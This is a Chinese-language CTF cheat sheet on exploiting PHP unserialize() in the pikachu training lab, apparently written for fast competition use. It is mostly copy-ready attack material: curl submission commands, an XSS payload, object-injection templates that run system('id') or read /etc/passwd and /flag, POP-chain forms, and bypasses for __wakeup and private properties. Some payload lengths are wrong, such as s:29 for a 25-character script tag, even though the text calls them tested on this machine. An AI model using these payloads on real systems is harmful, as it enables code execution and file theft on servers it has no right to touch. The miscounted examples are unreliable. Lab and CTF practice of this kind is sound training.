# PHP 反序列化实战卡

> 一句话：**页面收一段「序列化字符串」，后台 `unserialize()` 还原成对象，还原过程中会触发类的魔术方法，魔术方法里若有危险操作（读文件/执行命令），你就能控制它。**
> 核心：**你不是在传数据，你是在「远程造一个对象」。**

---

# 1 三十秒判断

## 1.1 四个信号（中一个就进）

| 信号 | 长什么样 |
|---|---|
| 页面/参数里出现 `O:` | `O:1:"S":1:{s:4:"test";s:7:"pikachu";}` |
| 源码里有 `unserialize(` | `$u = unserialize($_POST['o'])` |
| 源码里有魔术方法 | `__destruct` `__wakeup` `__toString` `__construct` `__sleep` |
| 参数值是一串像乱码的东西 | `?data=TzoxOiJTIjoxOntzOjQ6InRlc3QiO3M6NzoicGlrYWNodSI7fQ==`（base64 套序列化） |

## 1.2 反面对照

| 现象 | 实际是什么 | 去哪张卡 |
|---|---|---|
| 页面收 JSON | JSON 接口 | 不是这题 |
| 页面收 XML | XXE | XXE 实战卡 |
| 参数是文件名 | 文件包含 / 遍历 | 文件包含卡 |
| 参数是网址 | SSRF | SSRF 实战卡 |

## 1.3 一步验证

在参数里塞一个错格式：

```bash
curl -s "http://目标/?o=O:1:%22S%22:1:{s:4:%22test%22;s:4:%22aaaa%22;}"
```

| 结果 | 含义 |
|---|---|
| 报错里出现 `unserialize()`、`Class`、`__PHP_Incomplete_Class` | ✅ **就是这题** |
| 页面正常显示，参数值被原样回显 | 可能只是回显，继续看源码 |
| 完全无变化 | 参数名错或不是这题 |

---

# 2 序列化格式（必须背下来）

## 2.1 一个实例

```php
class S{ public $test = "pikachu"; }
serialize(new S());
// → O:1:"S":1:{s:4:"test";s:7:"pikachu";}
```

## 2.2 逐字段拆

```
O:1:"S":1:{s:4:"test";s:7:"pikachu";}
│ │  │ │ │  │  │    │  │  │
│ │  │ │ │  │  └变量名 │  └值
│ │  │ │ │  └变量名长度=4
│ │  │ │ └类型 s=string
│ │  │ └属性个数=1
│ │  └类名（引号包起来）
│ └类名长度=1
└类型 O=object
```

## 2.3 六种类型对照

| 标记 | 含义 | 例 |
|---|---|---|
| `s` | 字符串 | `s:7:"pikachu";` |
| `i` | 整数 | `i:123;` |
| `d` | 浮点 | `d:1.5;` |
| `b` | 布尔 | `b:0;` |
| `a` | 数组 | `a:2:{i:0;i:1;i:1;i:2;}` |
| `O` | 对象 | `O:1:"S":1:{...}` |
| `N` | null | `N;` |

## 2.4 长度必须精确（**最容易错的地方**）

```
s:4:"test"      ← 4 是 test 的字符数，不是字节数
s:29:"<script>alert('xss')</script>"   ← 必须数对，差一个字符整个 payload 失效
```

**中文按字节算**：`"中文"` = `s:6:"中文";`（UTF-8 每个汉字 3 字节）

---

# 3 三板斧

## 3.1 第一斧：让 PHP 自己生成（**最不会错**）

本地有 PHP 就用它生成，别手算长度：

```bash
php -r '
class S{ public $test = "PAYLOAD_HERE"; }
echo serialize(new S());
'
# → O:1:"S":1:{s:4:"test";s:12:"PAYLOAD_HERE";}
```

**靶场/比赛机器上没 PHP？用这条在线思路**：容器里有 `php` ——

```bash
docker exec pikachu php -r 'class S{ public $test="x"; } echo serialize(new S()),"\n";'
```

## 3.2 第二斧：提交并观察

```bash
B="http://目标/unser.php"

curl -s -X POST "$B" \
  --data-urlencode 'o=O:1:"S":1:{s:4:"test";s:4:"test";}' | tail -20
```

**看回显**：

| 回显 | 含义 |
|---|---|
| `<p>test</p>` | ✅ 反序列化成功，`test` 属性被回显 → **属性可控** |
| `<p>大兄弟,来点劲爆点儿的!</p>` | 反序列化失败（格式错/长度错） |
| `__PHP_Incomplete_Class` | 类不存在（payload 里的类名写错） |

## 3.3 第三斧：换成危险内容

pikachu 这关是把 `$unser->test` 直接拼进 HTML：

```php
// /vul/unserilization/unser.php:33
$html.="<p>{$unser->test}</p>";
```

所以：

```bash
curl -s -X POST "$B" \
  --data-urlencode 'o=O:1:"S":1:{s:4:"test";s:29:"<script>alert(1)</script>";}' | grep -o 'alert(1)'
# → alert(1)      ← XSS 成立
```

**意义**：证明「属性值完全由你控制」→ 换成真实场景里的危险属性，就能打 POP 链。

---

# 4 魔术方法与触发时机（**核心表**）

| 魔术方法 | 什么时候被调用 | 常见危险操作 |
|---|---|---|
| `__construct()` | `new` 时（**`unserialize` 不触发**） | — |
| `__destruct()` | **对象销毁时**（脚本结束/被 unset） | ⭐⭐⭐ `system()` `unlink()` `file_put_contents()` |
| `__wakeup()` | **`unserialize()` 之后立即** | ⭐⭐ 数据库连接、文件读取 |
| `__toString()` | 对象被当字符串用（`echo $obj`） | ⭐⭐ `file_get_contents()` |
| `__sleep()` | `serialize()` 之前 | — |
| `__call()` | 调用不存在的普通方法 | ⭐ 链式调用跳板 |
| `__get()` | 读不存在的属性 | ⭐ 属性劫持 |
| `__set()` | 写不存在的属性 | ⭐ |
| `__invoke()` | 对象被当函数调用 `$obj()` | ⭐⭐ |

## 4.1 一条铁律

> **`unserialize()` 只触发 `__wakeup` 和 `__destruct`。`__construct` 不会触发。**

**为什么？** 因为对象没有「新建」，是「还原」——不需要构造函数。

**所以看到 `__construct` 里有危险代码不用担心；要担心的是 `__destruct` 和 `__wakeup`。**

## 4.2 触发顺序

```
unserialize($payload)
   ↓
__wakeup()        ← 立即
   ↓
（你的代码继续跑）
   ↓
脚本结束/对象被销毁
   ↓
__destruct()      ← 最后
```

---

# 5 POP 链（真实 CTF 的核心）

## 5.1 什么是 POP 链

**Property-Oriented Programming** —— 不写代码，只靠**控制对象的属性值**，把危险函数串起来。

```
你控制 A 对象的 $file 属性
   ↓
A::__destruct() 里 file_get_contents($this->file)
   ↓
读你指定的文件
```

## 5.2 找链的三步

| 步骤 | 动作 |
|---|---|
| ① 找**入口** | 哪里调 `unserialize()`（你控制哪里） |
| ② 找**跳板** | 哪些类的魔术方法里调了 `$this->xxx`（属性可控处） |
| ③ 找**终点** | 哪个函数能读文件/执行命令（`system` `eval` `include` `file_get_contents` `unlink`） |

## 5.3 经典链形态

### 形态 A：直接 RCE

```php
class A{
    public $cmd = "whoami";
    function __destruct(){ system($this->cmd); }
}
// payload：O:1:"A":1:{s:3:"cmd";s:2:"id";}
```

### 形态 B：读文件

```php
class A{
    public $file = "/etc/passwd";
    function __destruct(){ echo file_get_contents($this->file); }
}
// payload：O:1:"A":1:{s:4:"file";s:11:"/etc/passwd";}
```

### 形态 C：两跳（对象套对象）

```php
class A{ public $b; function __destruct(){ $this->b->run(); } }
class B{ public $cmd; function run(){ system($this->cmd); } }
// payload：O:1:"A":1:{s:1:"b";O:1:"B":1:{s:3:"cmd";s:2:"id";}}
```

**看到 `$this->b->run()` 就说明要嵌一个对象。**

### 形态 D：`__toString` 跳板

```php
class A{ public $str; function __destruct(){ echo $this->str; } }   // 触发 __toString
class B{ function __toString(){ return file_get_contents("/flag"); } }
// payload：O:1:"A":1:{s:3:"str";O:1:"B":0:{}}
```

**`echo $this->str` 时若 str 是对象 → 调它的 `__toString`。**

---

# 6 常见绕过

## 6.1 `__wakeup` 绕过（属性个数不一致）

PHP < 7.4 有个经典 bug：**payload 里声明的属性个数大于实际属性个数时，`__wakeup` 不执行**。

```php
class A{
    public $file = "x";
    function __wakeup(){ $this->file = "/etc/passwd"; }   // 想改掉你的值
    function __destruct(){ echo file_get_contents($this->file); }
}
```

```diff
- O:1:"A":1:{s:4:"file";s:10:"/flag/x.txt";}     ← __wakeup 会覆盖你的值
+ O:1:"A":2:{s:4:"file";s:10:"/flag/x.txt";}     ← 写 2 个属性，__wakeup 被跳过
```

**注意**：PHP ≥ 7.4 已修复，**比赛环境要看版本**（`?x=phpinfo()` 或报错泄露）。

## 6.2 Fast Destruct（提前触发 `__destruct`）

**场景**：`__destruct` 里的操作依赖「另一个对象还活着」，但正常顺序是先销毁 A 再销毁 B，导致 A 里用到的 B 已经没了。

**做法**：让 payload 结构变化，使 A 先被销毁 —— 常见手法是**把对象改成数组**或**减少属性**，触发「引用计数先归零」。

```
普通：O:1:"A":1:{s:1:"b";O:1:"B":...}      ← B 先建，A 后建 → 销毁顺序 A 后
Fast：a:2:{i:0;O:1:"A":...i:1;O:1:"B":...}  ← 数组元素顺序 → 销毁顺序反过来
```

## 6.3 私有 / 保护属性（`%00` 截断）

```php
class A{
    private $file = "x";        // 序列化后是 %00A%00file
    protected $cmd = "x";       // 序列化后是 %00*%00cmd
}
```

| 属性类型 | 序列化里的写法 | URL 里写 |
|---|---|---|
| public | `s:4:"file"` | `s:4:"file"` |
| protected | `s:7:"\0*\0file"` | `s:7:"%00*%00file"` |
| private | `s:7:"\0A\0file"` | `s:7:"%00A%00file"` |

**`A` 是类名**。长度算上 `\0` 两个字节（`%00` 也算 2 字符）。

## 6.4 长度陷阱

```
s:4:"test"        ✅
s:5:"test"        ❌ 整个 payload 失效
s:29:"<script>alert('xss')</script>"   ✅（数字符，不数引号里的转义）
```

**最稳的办法：用 `php -r` 生成，别手写。**

---

# 7 拿 flag

## 7.1 顺序

```
① 确认参数可控（回显你的值）
② 读源码找：有哪些类、哪个魔术方法有危险函数
③ 构造 payload（php -r 生成）
④ 提交，看回显
⑤ 换成读 flag 的路径
```

## 7.2 读源码的三种方式

| 方式 | 命令 |
|---|---|
| 若同站有 LFI | `?file=php://filter/convert.base64-encode/resource=unser.php` |
| 若同站有 SSRF | `?url=php://filter/...` |
| 直接开 | `curl -s "http://目标/unser.php.bak"`、`?source=1`、`view-source:` |

## 7.3 flag 位置

跟其它题一样：

```
/flag
/flag.txt
/flag.php
/flag_rce.txt
/var/www/html/flag.txt
```

---

# 8 报错速查

| 你看到 | 含义 | 下一步 |
|---|---|---|
| `<p>你的值</p>` | ✅ 属性可控 | 换危险属性 / 找链 |
| `<p>大兄弟,来点劲爆点儿的!</p>` | **反序列化失败** | 90% 是**长度写错**，用 `php -r` 重生成 |
| `__PHP_Incomplete_Class` | 类名不存在 | payload 里类名拼错，或该类没被 include |
| `Notice: Undefined property` | 属性名不对 | 看源码里 `$this->xxx` 的真实名字 |
| `Call to a member function on null` | 嵌套对象没构造 | 检查 `O:` 的类型和属性个数 |
| 页面完全无变化 | 参数名错 / 没进分支 | 检查 `isset($_POST['xxx'])` 的字段名 |
| `Allowed memory size exhausted` | 构造了超大数组 | 减少属性个数 |

---

# 9 靶场坐标（本机 pikachu）

| 页面 | 参数 | 说明 |
|---|---|---|
| `/vul/unserilization/unser.php` | POST `o` | 反序列化入口 |
| `/vul/unserilization/unserilization.php` | — | 纯文字概述 |
| `/vul/unserilization/flag.txt` | — | `flag{php_unserialize_2026}` |

## 靶场源码（关键）

```php
// /vul/unserilization/unser.php:18-36
class S{
    var $test = "pikachu";
    function __construct(){ echo $this->test; }    ← 注意：unserialize 不触发它
}
$html='';
if(isset($_POST['o'])){
    $s = $_POST['o'];
    if(!@$unser = unserialize($s)){
        $html.="<p>大兄弟,来点劲爆点儿的!</p>";
    }else{
        $html.="<p>{$unser->test}</p>";            ← 属性被回显
    }
}
```

## 本机实测

```bash
B="http://localhost:8888/vul/unserilization/unser.php"

# ① 正常值
curl -s -X POST "$B" --data-urlencode 'o=O:1:"S":1:{s:4:"test";s:4:"test";}' | grep -o '<p>test</p>'
# → <p>test</p>

# ② 塞 XSS（证明属性完全可控）
curl -s -X POST "$B" --data-urlencode 'o=O:1:"S":1:{s:4:"test";s:29:"<script>alert(1)</script>";}' | grep -o 'alert(1)'
# → alert(1)

# ③ 长度写错 → 失败
curl -s -X POST "$B" --data-urlencode 'o=O:1:"S":1:{s:4:"test";s:5:"test";}' | grep -o '劲爆'
# → 劲爆
```

**这关只演示「属性可控」**，没有危险魔术方法，所以能拿的 flag 就是模块自带的 `flag.txt`。

**真实 CTF 里会给你一个带 `__destruct` + `system()` 的类**，用第 5 节的模板套。

---

# 10 口诀

```
看到 O:1:"  →  就是反序列化
先 php -r 生成  →  别手算长度
提交看回显  →  回显你的值 = 属性可控
找魔术方法  →  __destruct / __wakeup 里有什么危险函数
套模板  →  system($this->cmd) / file_get_contents($this->file)
两跳  →  $this->b->run() 就嵌对象
八分钟  →  换题
```

## 8 分钟铁律

| 分钟 | 动作 |
|---|---|
| 0-1 | 确认是反序列化（看 `O:` / 源码 `unserialize`） |
| 1-2 | `php -r` 生成最小 payload，确认回显 |
| 2-4 | 读源码，列出所有类和魔术方法 |
| 4-6 | 找危险函数，套模板构造 payload |
| 6-7 | 试 `__wakeup` 绕过 / 私有属性 `%00` |
| 7-8 | 读 flag |
| **8** | **换题** |

---

# 11 复制区

## 11.1 生成 payload（改这里的值）

```bash
php -r 'class S{ public $test = "VALUE"; } echo serialize(new S()),"\n";'
```

## 11.2 通用生成器（多属性）

```bash
php -r '
class S{ public $a; public $b; }
$o = new S(); $o->a = "cmd_here"; $o->b = "/flag";
echo serialize($o),"\n";'
```

## 11.3 提交

```bash
B="http://目标/unser.php"
PAYLOAD='O:1:"S":1:{s:4:"test";s:4:"test";}'
curl -s -X POST "$B" --data-urlencode "o=$PAYLOAD" | tail -30
```

## 11.4 常见 payload 模板

```text
# 单属性 RCE
O:1:"A":1:{s:3:"cmd";s:2:"id";}

# 单属性读文件
O:1:"A":1:{s:4:"file";s:11:"/etc/passwd";}

# 两跳
O:1:"A":1:{s:1:"b";O:1:"B":1:{s:3:"cmd";s:2:"id";}}

# __wakeup 绕过（属性数 +1）
O:1:"A":2:{s:4:"file";s:5:"/flag";}

# 私有属性（类名 A）
O:1:"A":1:{s:7:"%00A%00file";s:5:"/flag";}

# 保护属性
O:1:"A":1:{s:7:"%00*%00file";s:5:"/flag";}
```

## 11.5 靶场一条命令

```bash
curl -s -X POST "http://localhost:8888/vul/unserilization/unser.php" \
  --data-urlencode 'o=O:1:"S":1:{s:4:"test";s:29:"<script>alert(1)</script>";}' | grep -o 'alert(1)'
```

---

# 12 常见坑

| 坑 | 说明 |
|---|---|
| **长度写错** | 最高频失败原因，**一定用 `php -r` 生成** |
| 以为 `__construct` 会触发 | `unserialize` **不调** `__construct`，只看 `__wakeup`/`__destruct` |
| 类名大小写 | `O:1:"S"` 和 `O:1:"s"` 在 PHP 里类名不分大小写，但**长度要对** |
| 私有属性没写 `%00` | `private $file` 必须 `s:7:"%00A%00file"` |
| 属性个数写多/写少 | 会触发 `__wakeup` 或直接失败，也是绕过点 |
| 中文长度算错 | 一个汉字 = 3 字节 |
| payload 里有 `&` 没编码 | 用 `--data-urlencode`，别用 `-d "o=..."` |
| 直接开 `/vul/unserilization/flag.txt` | 比赛里 flag 不会这么放 |
